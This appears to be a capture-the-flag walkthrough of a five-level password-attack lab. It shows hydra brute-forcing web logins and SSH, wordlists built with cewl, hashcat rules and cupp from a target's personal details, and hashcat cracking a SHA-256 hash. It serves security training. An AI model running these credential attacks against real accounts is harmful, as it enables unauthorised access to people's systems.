## Scenario

> Marco Bianchi, a systems administrator, recently deployed several internal services, including a firewall console, employee portal, social platform, and SSH access to critical infrastructure. Due to tight deadlines and operational pressure, Marco reused weak, predictable, and pattern-based passwords across multiple systems.
> 
> Your objective is to conduct a password security assessment to identify weaknesses in Marco's authentication practices.
> 
> Start by accessing the main application at http://10.113.167.113:5000. From there, you will be guided through each stage of the challenge, uncovering and exploiting weaknesses in Marco's password usage.

Access via: `http://10.113.167.113:5000`

## Level 1: FirewallOS Default Credentials

Landed on the main application and moved straight to port 5001, where the room's Level 1 tab pointed at a firewall with default credentials.

![The main application landing page listing Level 1 through Level 5 challenge tabs.](./img/checkmate-level1-main-app-overview.png)

![The FirewallOS management console login page with a pre-filled admin username.](./img/checkmate-level1-firewallos-login.png)

I searched the web for FirewallOS's default credentials before trying anything.

![A search result listing default credentials for various firewall operating systems.](./img/checkmate-level1-default-creds-search.png)

Tried the listed defaults in turn and none of them worked, so instead of chasing more vendor guesses I ran a quick common-password brute force against the login form.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hydra -l admin -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/xato-net-10-million-passwords-10.txt 10.113.167.113 -s 5001 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials." -f

Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-05 15:26:28
[DATA] max 10 tasks per 1 server, overall 10 tasks, 10 login tries (l:1/p:10), ~1 try per task
[DATA] attacking http-post-form://10.113.167.113:5001/login:username=^USER^&password=^PASS^:F=Invalid credentials.
[5001][http-post-form] host: 10.113.167.113   login: admin   password: —REDACTED—
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-05 15:26:29
```

That cracked it straight away.

### Question — What is the password for Level 1?

**Answer:** `—REDACTED—`

Logging in with it opened the FirewallOS dashboard, where a system message pointed at the next target: "Secure internal employee portal next."

![The FirewallOS dashboard after login, showing a system message pointing to the next target.](./img/checkmate-level1-firewallos-dashboard.png)

## Level 2: Employee Login Portal

The next tab named the target directly: an internal Employee Login panel on jobs.thm:5002, with passwords built from common company keywords.

![The main application's Level 2 tab describing the internal Employee Login panel.](./img/checkmate-level2-main-app-tab.png)

Clicking through landed on the Engineering Careers site, with an Employee Login button in the corner.

![The Engineering Careers site with an Employee Login button in the corner.](./img/checkmate-level2-careers-site.png)

The login panel itself already had a username filled in: marco, matching the admin login from the firewall dashboard.

![The Employee Login panel with the username marco pre-filled.](./img/checkmate-level2-employee-login.png)

A manual test payload came back as expected.

![The Employee Login panel showing an invalid credentials error after a manual test.](./img/checkmate-level2-invalid-credentials.png)

I scraped the jobs site for its own vocabulary and worked from there.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ cewl http://10.113.167.113:5002 -w words.txt

CeWL 6.2.1 (More Fixes) Robin Wood (robin@digi.ninja) (https://digi.ninja/)
```

**Breakdown:**

- `cewl` runs the Custom Word List generator, which spiders a site and collects the words it finds on the page

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ wc -l words.txt

109 words.txt
```

Assuming the scrape alone wouldn't be enough, I expanded it with a standard mutation rule set before trying anything against the login form.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hashcat --stdout words.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemStill.rule > wordlist.txt
```

**Breakdown:**

- `hashcat` runs the hashcat password-recovery tool
- `--stdout` makes hashcat print the candidate passwords it generates instead of trying to crack a hash with them
- `words.txt` is the base word list to transform
- `-r /usr/share/hashcat/rules/OneRuleToRuleThemStill.rule` applies this rule file to every word, generating variants such as case changes, appended digits, and leetspeak substitutions
- `> wordlist.txt` redirects the generated candidates into `wordlist.txt` instead of the terminal

The command expands the 109 scraped words into a much larger list of likely password variants.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ wc -l wordlist.txt

5277126 wordlist.txt
```

The expanded list held just over 5.2 million candidates. I ran it through `sort` to remove the duplicate candidates the rule file had generated more than once. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sort -u wordlist.txt -o password.txt
```

Deduplication cut the list down to roughly 3.9 million unique candidates.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ wc -l password.txt

3895754 password.txt
```

With the big list ready, I went to brute-force the login, but tried the plain scraped words first as a baseline before reaching for the expanded set.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hydra -l marco -P words.txt 10.113.167.113 -s 5002 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials." -f -I

Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-05 15:39:38
[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 109 login tries (l:1/p:109), ~7 tries per task
[DATA] attacking http-post-form://10.113.167.113:5002/login:username=^USER^&password=^PASS^:F=Invalid credentials.
[5002][http-post-form] host: 10.113.167.113   login: marco   password: —REDACTED—
[STATUS] attack finished for 10.113.167.113 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-05 15:39:39
```

That worked immediately, so the whole expanded 3.9-million-entry list turned out to be unnecessary.

### Question — What is the password for Level 2?

**Answer:** `—REDACTED—`

Logging in landed on Marco's employee profile, which listed his nickname (marky) and birthdate (14021995) alongside his full name, details that would come in handy for the next stage.

![Marco's employee profile page listing his nickname and birthdate.](./img/checkmate-level2-employee-profile.png)

## Level 3: Social Platform Login

Went to the internal social platform at social.thm:5003 and landed on the login page as instructed. Its login page carried a hint pointing straight back at the jobs.thm portal.

![The social platform's login page with a hint pointing back to the jobs portal.](./img/checkmate-level3-social-login.png)

I built a dictionary from Marco's own personal details.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ cupp -i

 ___________
   cupp.py!                 # Common
      \                     # User
       \   ,__,             # Passwords
        \  (oo)____         # Profiler
           (__)    )\
              ||--|| *      [ Muris Kurgas | j0rgan@remote-exploit.org ]
                            [ Mebus | https://github.com/Mebus/]


[+] Insert the information about the victim to make a dictionary
[+] If you don't know all the info, just hit enter when asked! ;)

> First Name: Marco
> Surname: Bianchi
> Nickname: marky
> Birthdate (DDMMYYYY): 14021995


> Partners) name:
> Partners) nickname:
> Partners) birthdate (DDMMYYYY):


> Child's name:
> Child's nickname:
> Child's birthdate (DDMMYYYY):


> Pet's name:
> Company name:


> Do you want to add some key words about the victim? Y/[N]:
> Do you want to add special chars at the end of words? Y/[N]:
> Do you want to add some random numbers at the end of words? Y/[N]:
> Leet mode? (i.e. leet = 1337) Y/[N]:

[+] Now making a dictionary...
[+] Sorting list and removing duplicates...
[+] Saving dictionary to marco.txt, counting 2816 words.
[+] Now load your pistolero with marco.txt and shoot! Good luck!
```

**Breakdown:**

- `cupp` runs the Common User Passwords Profiler

Fed in from the profile page were the full name, nickname, and birthdate; the partner, child, pet, and company fields were left blank, and none of the optional keyword, special-character, number, or leetspeak additions were turned on. The tool saved 2,816 candidate passwords to `marco.txt`.

Used this list with `hydra`.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hydra -l marco -P marco.txt 10.113.167.113 -s 5003 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials." -f

Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-05 15:45:21
[DATA] max 16 tasks per 1 server, overall 16 tasks, 2816 login tries (l:1/p:2816), ~176 tries per task
[DATA] attacking http-post-form://10.113.167.113:5003/login:username=^USER^&password=^PASS^:F=Invalid credentials.
[5003][http-post-form] host: 10.113.167.113   login: marco   password: —REDACTED—
[STATUS] attack finished for 10.113.167.113 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-05 15:45:28
```
### Question — What is the password for Level 3?

**Answer:** `—REDACTED—`

Signing in revealed a post from Marco giving away his password pattern.

![Marco's social feed showing a post that reveals his password pattern.](./img/checkmate-level3-social-feed-post.png)

## Level 4: Profile Picture Filename

The next tab explained that the social platform renames uploaded files to the SHA-256 hash of their original filename, saved in the format `(SHA256).png`, and asked for the original filename of Marco's uploaded profile picture.

![The main application's Level 4 tab describing the profile picture filename task.](./img/checkmate-level4-main-app-tab.png)

Viewing the page source of the social feed showed the uploaded avatar's path directly.

![The social feed's page source showing the uploaded avatar path, with the hash redacted.](./img/checkmate-level4-page-source-hash.png)

I ran it through hashid for the hashcat mode number.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hashid -m —REDACTED—

Analyzing '—REDACTED—'
[+] Snefru-256
[+] SHA-256 [Hashcat Mode: 1400]
[+] RIPEMD-256
[+] Haval-256
[+] GOST R 34.11-94 [Hashcat Mode: 6900]
[+] GOST CryptoPro S-Box
[+] SHA3-256 [Hashcat Mode: 5000]
[+] Skein-256
[+] Skein-512(256)
```

Then cracked it with hydra against `rockyou.txt`

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hashcat -a 0 -m 1400 —REDACTED— /usr/share/wordlists/rockyou.txt

hashcat (v8.0.0) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-AMD Ryzen 7 7800X3D 8-Core Processor, 1891/3847 MB (1923 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 17 bits, 131072 entries, 0x0001ffff mask, 524288 bytes
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Salted
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Hardware monitoring interface not found on your system.
Watchdog: Temperature abort trigger disabled.

Host memory allocated for this attack: 514 MB (4372 MB free)

—REDACTED—:—REDACTED—

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1400 (SHA2-256)
Hash.Target......: —REDACTED—
Time.Started.....: Sat Dec  5 15:56:44 2026 (0 secs)
Time.Estimated...: Sat Dec  5 15:56:44 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  2600.8 kH/s (0.23ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 4096/14344392 (0.03%)
Rejected.........: 0/4096 (0.00%)
Restore.Point....: 0/14344392 (0.00%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 123456 -> oooooo

Started: Sat Dec  5 15:56:41 2026
Stopped: Sat Dec  5 15:56:44 2026
```

### Question — What is the password for Level 4?

**Answer:** `—REDACTED—`

## Level 5: SSH Brute Force

The final tab pointed straight at Marco's own social post, saying to use its pattern to build a targeted wordlist and brute-force SSH as marco.

![The main application's Level 5 tab describing the SSH brute-force task.](./img/checkmate-level5-main-app-tab.png)

The post itself had already laid the pattern out: take a company keyword, capitalise it, then append a year such as 2024 and an exclamation mark. I turned that into a hashcat rule and tested it against the same company-keyword list scraped earlier from jobs.thm.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ vim custom.rule

┌──(—REDACTED—㉿kali)-[~]
└─$ cat custom.rule

c $2 $0 $2 $4 $!
```

**Breakdown:**
- `c` capitalises the first character of the word and lowercases the rest
- `$2` appends the character `2`
- `$0` appends the character `0`
- `$2` appends another `2`
-  `$4` appends the character `4`
- `$!` appends an exclamation mark

The rule turns a plain word into a capitalised version of itself with `2024!` appended, matching the pattern from Marco's post exactly.

Then, I ran it through `hashcat` to turn the scraped company keywords into password candidates shaped exactly like Marco's described pattern. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hashcat --stdout words.txt -r custom.rule > passwd.txt
```


```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ wc -l passwd.txt

109 passwd.txt
```

Before brute-forcing SSH, I checked whether it was sitting on its default port.

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap 10.113.167.113 -p22

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 16:08 +0200
Nmap scan report for 10.113.167.113
Host is up (0.034s latency).

PORT   STATE    SERVICE
22/tcp filtered ssh

Nmap done: 1 IP address (1 host up) scanned in 2.98 seconds
```

The scan came back `filtered` rather than a definite `closed`; seems like it was indeed on the default port. 

Ran the bruteforce. 

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ hydra -l marco -P passwd.txt ssh://10.113.167.113 -f

Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-05 16:10:19
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 109 login tries (l:1/p:109), ~7 tries per task
[DATA] attacking ssh://10.113.167.113:22/
[22][ssh] host: 10.113.167.113   login: marco   password: —REDACTED—
[STATUS] attack finished for 10.113.167.113 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-05 16:10:21
```

And received a hit instantly. 
### Question — What is the password for Level 5?

**Answer:** `—REDACTED—`